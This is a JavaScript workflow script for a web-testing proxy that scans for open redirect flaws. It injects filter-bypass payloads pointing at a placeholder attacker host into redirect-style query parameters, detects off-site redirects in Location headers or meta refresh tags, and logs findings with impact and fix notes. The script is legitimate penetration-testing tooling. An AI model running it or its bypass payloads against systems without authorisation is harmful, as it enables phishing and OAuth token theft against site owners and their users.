/**
 * ============================================================================
 *  ACTIVE WORKFLOW — Open Redirect Prober
 * ============================================================================
 *  WHAT IT DOES
 *    Injects a set of "evil host" payloads into redirect-style parameters and
 *    checks whether the response redirects OFF-SITE to the attacker host. Covers
 *    the classic filter bypasses (//evil, /\evil, whitelisted-host.evil, etc.).
 *
 *  HOW TO RUN
 *    Right-click request -> Run workflow -> Open Redirect Prober.
 *    Build: Active Start -> Javascript(this) -> Active End.
 *
 *  @param {HttpInput} input
 *  @param {SDK} sdk
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("OpenRedirect Prober: no request."); return; }

  const EVIL = "evil-oob.example";  // change to a host you control for a true PoC
  const respHeaderVal = (res, name) => {
    const headers = (res.response.getHeaders && res.response.getHeaders()) || {};
    const lower = name.toLowerCase();
    for (const k in headers) if (k.toLowerCase() === lower) return (headers[k] || []).join(", ");
    return undefined;
  };

  // Payloads that defeat common naive filters.
  const payloads = [
    `https://${EVIL}`,
    `//${EVIL}`,
    `/\\${EVIL}`,
    `https:/${EVIL}`,
    `https://${EVIL}%2f%2e%2e`,
    `https://whitelisted.com.${EVIL}`,
    `https://whitelisted.com@${EVIL}`,
    `http://${EVIL}`,
    `\\/\\/${EVIL}`,
    `https://${EVIL}/%2e%2e`,
  ];

  const REDIR_PARAMS = /\b(url|uri|next|redirect|redirect_uri|redirect_url|return|returnto|return_to|returnurl|dest|destination|continue|forward|go|goto|out|to|link|target|r|u)\b/i;

  const sendWithParam = async (paramName, payload) => {
    const spec = request.toSpec();
    const query = request.getQuery() || "";
    const parts = query.split("&").filter(Boolean);
    let replaced = false;
    const rebuilt = parts.map((p) => {
      const eq = p.indexOf("=");
      const name = eq === -1 ? p : p.slice(0, eq);
      if (name === paramName) { replaced = true; return name + "=" + encodeURIComponent(payload); }
      return p;
    });
    if (!replaced) rebuilt.push(paramName + "=" + encodeURIComponent(payload));
    const newQuery = rebuilt.join("&");
    try { spec.setQuery(newQuery); }
    catch (e) { try { spec.setPath(request.getPath() + "?" + newQuery); } catch (e2) {} }
    return sdk.requests.send(spec);
  };

  const query = request.getQuery() || "";
  let names = query.split("&").filter(Boolean).map((p) => (p.indexOf("=") === -1 ? p : p.slice(0, p.indexOf("="))));
  // Prefer redirect-looking params but fall back to testing all.
  const preferred = names.filter((n) => REDIR_PARAMS.test(n));
  if (preferred.length) names = preferred;
  if (!names.length) { sdk.console.log("OpenRedirect Prober: no query params."); return; }

  for (const name of names) {
    for (const p of payloads) {
      let res;
      try { res = await sendWithParam(name, p); } catch (e) { continue; }
      const code = res.response.getCode();
      const loc = respHeaderVal(res, "location") || "";
      const body = (() => { try { return res.response.getBody() ? sdk.asString(res.response.getBody()) : ""; } catch (e) { return ""; } })();
      const inLoc = loc.indexOf(EVIL) !== -1 && code >= 300 && code < 400;
      const inMeta = /http-equiv=["']?refresh/i.test(body) && body.indexOf(EVIL) !== -1;
      if (inLoc || inMeta) {
        sdk.console.log(`[OpenRedirect] param "${name}" redirects to ${EVIL} via ${p} (${inLoc ? "Location" : "meta refresh"})`);
        await sdk.findings.create({
          title: `Open redirect — param "${name}"`,
          description:
            `Param "${name}" on ${request.getPath()} redirected to the attacker host (${EVIL}) using:\n  ${p}\n` +
            `Mechanism: ${inLoc ? `Location header (${code})` : "meta refresh in body"}.\n\n` +
            `Impact: phishing, OAuth 'redirect_uri' token theft, SSRF filter bypass chains. ` +
            `Fix: allow-list exact redirect targets or use server-side mapping; reject absolute/` +
            `protocol-relative URLs.`,
          reporter: "Active: Open Redirect Prober",
          request: res.request,
        });
        return;
      }
    }
  }
  sdk.console.log("OpenRedirect Prober: no off-site redirect confirmed.");
}
